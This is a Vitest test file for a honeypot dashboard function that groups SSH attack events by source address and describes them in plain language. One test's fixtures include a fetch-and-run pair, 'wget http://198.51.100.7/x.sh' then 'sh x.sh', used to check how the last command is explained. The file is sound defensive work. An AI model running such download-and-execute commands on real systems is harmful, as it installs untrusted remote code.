import { describe, it, expect } from "vitest";
import { groupFeed } from "../lib/feed";

const T0 = Date.parse("2026-12-24T08:35:00.000Z");
let clock = 0;
/** One event, a second after the last one. */
const ev = (src_ip, session_id, over = {}) => ({
  timestamp: new Date(T0 + 1000 * clock++).toISOString(),
  src_ip, session_id, username: null, password: null, command: null,
  country_iso: "BG", asn: 64512, org: "Example", city: null, ...over,
});
const login = (username, password) => ({ username, password });
const run = (command) => ({ command });
const newestFirst = (...events) => events.reverse();

describe("groupFeed", () => {
  it("makes one group of thirty events from one address", () => {
    const events = newestFirst(...Array.from({ length: 30 }, () => ev("203.0.113.1", "a", run("uname -a"))));
    const { groups, window } = groupFeed(events, { limit: 30 });
    expect(groups).toHaveLength(1);
    expect(groups[0]).toMatchObject({
      ip: "203.0.113.1", country_iso: "BG", asn: 64512, events: 30, visitCount: 1, commandCount: 30,
      // The visit was under way when the list began, so thirty is a floor.
      atLeast: true,
      sentence: "Ran at least 30 commands.",
      login: null,
    });
    expect(groups[0].lastCommand.note).toMatch(/^Asks for the system's name/);
    expect(window).toMatchObject({ events: 30, addresses: 1, complete: false, text: "The newest 30 events, over 29 seconds." });
  });

  it("keeps an address together when others come between its visits, last heard from first", () => {
    const events = newestFirst(
      ev("203.0.113.1", "a"), ev("203.0.113.1", "a", login("root", "1")),
      ev("203.0.113.2", "b"),
      ev("203.0.113.1", "c"), ev("203.0.113.1", "c", login("root", "2")), ev("203.0.113.1", "c", run("id")),
      ev("203.0.113.3", "d"), ev("203.0.113.3", "d", login("0", "0"))
    );
    const { groups } = groupFeed(events, { limit: 8 });
    expect(groups.map((g) => g.ip)).toEqual(["203.0.113.3", "203.0.113.1", "203.0.113.2"]);
    expect(groups[1].visits.map((v) => v.session_id)).toEqual(["c", "a"]);
    expect(groups.map((g) => g.sentence)).toEqual([
      "Tried to log in once and has not run a command.",
      "Got in and ran 1 command in 2 visits.",
      "Connected without trying to log in.",
    ]);
  });

  it("only says a login worked when a command followed it in the same visit", () => {
    const { groups } = groupFeed(
      newestFirst(
        ev("203.0.113.1", "a"), ev("203.0.113.1", "a", login("admin", "x")), ev("203.0.113.1", "a", login("root", "y")), ev("203.0.113.1", "a", run("id")),
        ev("203.0.113.1", "b"), ev("203.0.113.1", "b", login("root", "z")),
        ev("203.0.113.2", "c", login("root", "w"))
      ),
      { limit: 7 }
    );
    expect(groups[1].login).toMatchObject({ password: "y", worked: true, session_id: "a", text: "Got in with this login." });
    expect(groups[0].login).toMatchObject({ password: "w", worked: false });
    expect(groups[0].login.text).not.toMatch(/fail|refus|wrong/i);
  });

  it("calls its figures totals only when the list holds everything", () => {
    const cut = [ev("203.0.113.1", "a", run("id"))];
    expect(groupFeed(cut, { limit: 100 }).groups[0].atLeast).toBe(false);
    expect(groupFeed(cut, { limit: 100 }).window.text).toBe("All 1 event.");
    expect(groupFeed(cut, { limit: 1 }).groups[0].atLeast).toBe(true);
    // Not told how many were asked for: assume there is more.
    expect(groupFeed(cut).window).toMatchObject({ complete: false, text: "The newest event." });
  });

  it("counts an event once, and not the honeypot's own log lines", () => {
    const id = ev("203.0.113.1", "a", run("id"));
    const note = ev("203.0.113.1", "a", run("Remote SSH version: SSH-2.0-Go"));
    expect(groupFeed([note, id, { ...id }], { limit: 3 }).groups[0]).toMatchObject({ events: 2, commandCount: 1, lastCommand: { command: "id" } });
  });

  it("explains the last command by what came before it in the visit", () => {
    const { groups } = groupFeed(
      newestFirst(
        ev("203.0.113.1", "a"), ev("203.0.113.1", "a", run("wget http://198.51.100.7/x.sh")), ev("203.0.113.1", "a", run("sh x.sh")),
      ),
      { limit: 3 }
    );
    expect(groups[0].lastCommand).toMatchObject({ command: "sh x.sh", note: "Runs the downloaded file x.sh" });
  });

  it("copes with missing fields and unsorted lists", () => {
    const a = ev(null, null, { country_iso: null, asn: null, org: null });
    const b = ev("203.0.113.9", "z", { country_iso: null, asn: null, org: null });
    const { groups } = groupFeed([a, b], { limit: 2 });
    expect(groups.map((g) => g.key)).toEqual(["203.0.113.9", "unknown"]);
    expect(groups[0]).toMatchObject({ country_iso: null, org: null, sentence: "Connected without trying to log in." });
    expect(groupFeed([{ ...a, timestamp: null }], { limit: 1 }).window.text).not.toMatch(/NaN|—/);
  });

  it.each([null, undefined, [], {}])("is empty for %j", (rows) => {
    expect(groupFeed(rows)).toEqual({
      groups: [], window: { events: 0, addresses: 0, complete: false, from: null, to: null, text: "No events yet." },
    });
  });
});
